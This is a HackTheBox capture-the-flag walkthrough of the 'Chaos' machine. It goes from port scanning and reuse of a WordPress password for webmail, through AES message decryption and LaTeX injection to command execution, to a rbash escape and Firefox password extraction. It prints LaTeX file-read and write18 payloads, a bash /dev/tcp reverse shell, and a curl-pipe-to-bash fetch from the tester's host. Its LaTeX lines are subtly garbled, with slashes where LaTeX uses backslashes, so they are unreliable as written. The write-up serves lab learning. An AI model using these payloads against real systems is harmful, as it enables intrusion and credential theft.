---
title: "Chaos HackTheBox Writeup: Email Credentials, AES and LaTeX Injection"
description: >-
  Chaos HackTheBox Medium Linux machine writeup covering Password Guessing,
  Abusing e-mail service (claws-mail), Crypto Challenge (Decrypt Secret Message
  - AES Encrypted), LaTeX Injection (RCE), with pr
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - medium
  - chaos
  - password-guessing
  - abusing-e-mail-service-claws-mail
  - latex-injection-rce
  - bypassing-rbash-restricted-bash
  - extracting-credentials-from-firefox-profile
  - penetration-testing
  - privilege-escalation
---

# Chaos

{% embed url="https://app.hackthebox.com/machines/Chaos" %}

{% hint style="warning" %}
**Skills:**

* Password Guessing
* Abusing e-mail service (claws-mail)
* Crypto Challenge (Decrypt Secret Message - AES Encrypted)
* LaTeX Injection (RCE)
* Bypassing rbash (Restricted Bash)
* Extracting Credentials from Firefox Profile
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2869).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/{70B3A7B9-6188-47CE-AC9D-BC44555F0424}.png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvvv 10.10.10.120 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{8637BA8B-D422-426D-8830-47F8F9543716}.png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with ExtractPorts (**&#x38;0.110,143.993.995,10000)

Use the extractPorts function to display open ports in a concise format and copy them to the clipboard.

<figure><img src="../../../.gitbook/assets/{7CDE77E1-88EA-41E1-9182-814286D69E48}.png" alt="" width="563"><figcaption></figcaption></figure>

**Port Version Scan with Nmap:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p80,110,143,993,995,10000 10.10.10.120 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2870).png" alt=""><figcaption></figcaption></figure>

## **Exploitation**

#### **Port 80 - Web Enumeration**

Direct access via IP is blocked. We therefore add the `chaos.htb` domain in `/etc/hosts`.

<figure><img src="../../../.gitbook/assets/{9500F56C-4582-490F-B51E-55D0E04DB221}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{4FE99E6E-196B-48D0-9891-E8FD9C403071}.png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{1596CF3F-80BE-4E63-9C8F-A27BB29D593A}.png" alt=""><figcaption></figcaption></figure>

#### **Directory Fuzzing**

```bash
gobuster dir -u http://chaos.htb/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100 -r
```

No results.

<figure><img src="../../../.gitbook/assets/{25D8CA6E-70CF-42FD-A2B7-9E0175D42B3B}.png" alt=""><figcaption></figcaption></figure>

**Fuzzing via l'adresse IP :**

```bash
gobuster dir -u http://10.10.10.120 -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100 -r
```

We find a folder `/wp` indicating WordPress.

<figure><img src="../../../.gitbook/assets/{03982E5B-29D5-4C96-8074-1A146502D79A}.png" alt=""><figcaption></figcaption></figure>

Add the `wordpress.chaos.htb` subdomain to `/etc/hosts`.

<figure><img src="../../../.gitbook/assets/{3631936B-8AA1-4C66-A3DF-18719A78485F}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{05592AE1-1B88-4512-B12D-74F76D58C5EC}.png" alt="" width="563"><figcaption></figcaption></figure>

### **WordPress Enumeration**

<figure><img src="../../../.gitbook/assets/image (2871).png" alt=""><figcaption></figcaption></figure>

We find a `Human` user on WordPress.

<figure><img src="../../../.gitbook/assets/image (2872).png" alt=""><figcaption></figcaption></figure>

### **Password Guessing**

A WordPress article contains a password. We test `Human` and it works.

<figure><img src="../../../.gitbook/assets/image (2873).png" alt=""><figcaption></figcaption></figure>

We find credentials for a webmail:

* **username**: ayush
* **password**: jiujitsu

## **Port 993/995 - Webmail**

Port 993 indicates an IMAP mail server.

<figure><img src="../../../.gitbook/assets/image (2875).png" alt=""><figcaption></figcaption></figure>

We use `claws-mail` to access Ayush's mailbox.

```bash
claws-mail
```

<figure><img src="../../../.gitbook/assets/{C5AD9C13-EB8E-4368-A0A4-A0676498D4B9}.png" alt="" width="415"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{DC3C6847-4A58-47AF-B7DA-FE60510B40C5}.png" alt="" width="563"><figcaption></figcaption></figure>

In an email we find two attached files and the message:

> Hi, Sahay
>
> Check the enmsg.txt file. You're the XD password. I also attached the script I used to encrypt. Thank you.

<figure><img src="../../../.gitbook/assets/{D46A14D5-0124-453F-8B24-01F37B8171CE}.png" alt=""><figcaption></figcaption></figure>

## **Decrypt Secret Message - AES Encrypted**

<figure><img src="../../../.gitbook/assets/image (2876).png" alt=""><figcaption></figcaption></figure>

We identified a `decrypt.py` script on GitHub, which belongs to the same project

<figure><img src="../../../.gitbook/assets/image (2877).png" alt=""><figcaption></figcaption></figure>

{% embed url="https://github.com/vj0shii/File-Encryption-Script/blob/master/decrypt.py" %}

#### On execute:

```bash
python3 decrypt.py
Enter filename: ./enim_msg.txt
Enter password: sahay
```

Content is decoded with `base64`:

<figure><img src="../../../.gitbook/assets/{2357600A-2C93-4BDB-B3EA-625F2DB12002}.png" alt=""><figcaption></figcaption></figure>

```bash
cat im_msg.txt | base64 -d; echo
```

Message reveals a LaTeX service on `http://chaos.htb/J00_w1ll_f1Nd_n07H1n9_H3r3`

> **Hi Sahay,**
>
> Please discover our new service that creates PDFs.
>
> P.S. – As you advised me, I encrypted the important message.
>
> [http://chaos.htb/J00/\_w1ll/\_f1Nd/\_n07H1n9/\_H3r3](http://chaos.htb/J00_w1ll_f1Nd_n07H1n9_H3r3)
>
> **Blocking controls**
>
> Thanks, **Ayush**
>
> Thanks, Ayush

<figure><img src="../../../.gitbook/assets/{4F08ABD9-C9C6-40D2-885E-2FF781D45E61}.png" alt=""><figcaption></figcaption></figure>

## **LaTeX Injection Vulnerability**

### LaTeX Injection (file reader)

<figure><img src="../../../.gitbook/assets/{D11A817B-9E75-4F22-9048-F28ADB0BFF85}.png" alt=""><figcaption></figcaption></figure>

We intercept the request

<figure><img src="../../../.gitbook/assets/{B80F570A-F75F-4E0F-BACE-44ED121823D2}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{3F31B925-0999-4D13-89B1-689C3CC6E967}.png" alt=""><figcaption></figcaption></figure>

#### Document PDF LaTeX:

<figure><img src="../../../.gitbook/assets/{786F4FBA-A05A-448B-98E7-D809F646870F}.png" alt=""><figcaption></figcaption></figure>

We inject:

```latex
/input{/etc/passwd}
/include{password}
```

<figure><img src="../../../.gitbook/assets/{7650F86A-4514-4582-B2BE-61E6B10C4C49}.png" alt=""><figcaption></figcaption></figure>

### **LaTeX RCE Exploitation**

We execute a `id` command via:

```latex
/immediate/write18{id > output}
/newread/file
/openin/file=output
/read/file to/line
/text{/line}
/closein/file
```

<figure><img src="../../../.gitbook/assets/{9AFA8CE4-D320-4F50-B4D1-22DC77AC3151}.png" alt=""><figcaption></figcaption></figure>

#### **Reverse Shell**

We listen to port 443:

```bash
nc -nvlp 443
```

We create a `index.html` bash script:

```bash
 #!/bin/bash
 bash -i >& /dev/tcp/10.10.14.61/443 0>&1
```

We launch a web server:

```bash
python3 -m http.server 80
```

Payload injection:

```latex
/immediate/write18{curl http://10.10.14.61 | bash > output}
/newread/file
/openin/file=output
/read/file to/line
/text{/line}
/closein/file
```

<figure><img src="../../../.gitbook/assets/{E55FC9DB-C9E4-4D6E-9449-1FB79DC8AB03}.png" alt=""><figcaption></figcaption></figure>

## **Privilege Escalation**

### **Pivoting User Ayush - Bypass rbash**

We connect as Ayush, but we are limited to a `rbash` shell.

<figure><img src="../../../.gitbook/assets/{E7269D07-4C20-424B-9EF7-9E712E9408C2}.png" alt=""><figcaption></figcaption></figure>

List of available commands:

```bash
compgen -c
```

We find `tar` and bypass `rbash` with:

<figure><img src="../../../.gitbook/assets/image (2878).png" alt="" width="279"><figcaption></figcaption></figure>

{% embed url="https://gtfobins.github.io/gtfobins/tar/#shell" %}

```bash
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec/bin/bash
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

<figure><img src="../../../.gitbook/assets/{BD5A2740-866A-49E0-82EF-6940008D6F95}.png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

We get access to a full shell and recover `user.txt`.

<figure><img src="../../../.gitbook/assets/{98F8D35D-EB11-44D9-9471-3B2812FC3AE2}.png" alt="" width="449"><figcaption></figcaption></figure>

## **Firefox Credential Extraction**

In the `.mozilla` folder of Ayush we find `key4.db` and `logins.json`.

<figure><img src="../../../.gitbook/assets/{ABE56395-52E7-47A5-A158-2751DAA891DF}.png" alt=""><figcaption></figcaption></figure>

We transfer them to our machine:

<figure><img src="../../../.gitbook/assets/image (2879).png" alt=""><figcaption></figcaption></figure>

```bash
python3 -m http.server 8080
wget -r chaos.htb:8080
```

<figure><img src="../../../.gitbook/assets/{7F048C52-413C-411D-AA78-D13832493613}.png" alt=""><figcaption></figcaption></figure>

Decrypting IDs with `firefox_decrypt.py`:

{% embed url="https://github.com/unode/firefox_decrypt" %}

```bash
python3 firefox_decrypt.py chaos.htb:8080
```

We enter `jiujitsu` as the main password and recover:

<figure><img src="../../../.gitbook/assets/{CC0C45D8-BED8-4DDE-A59A-21B9B6FD2174}.png" alt=""><figcaption></figcaption></figure>

> Main password for profile chaos.htb:8080/bzo7sjt1.default
>
> Website: https://chaos.htb:10000
>
> Username: 'root' Password: 'Thiv8wrej/\~

Root connection:

<figure><img src="../../../.gitbook/assets/{3BD0E5C2-8D36-4A6D-AF06-97FAD812FE32}.png" alt=""><figcaption></figcaption></figure>

### Flag root.txt

<figure><img src="../../../.gitbook/assets/{CEA5FF13-54E3-498F-B626-BF62E54A32FC}.png" alt="" width="494"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2880).png" alt="" width="343"><figcaption></figcaption></figure>
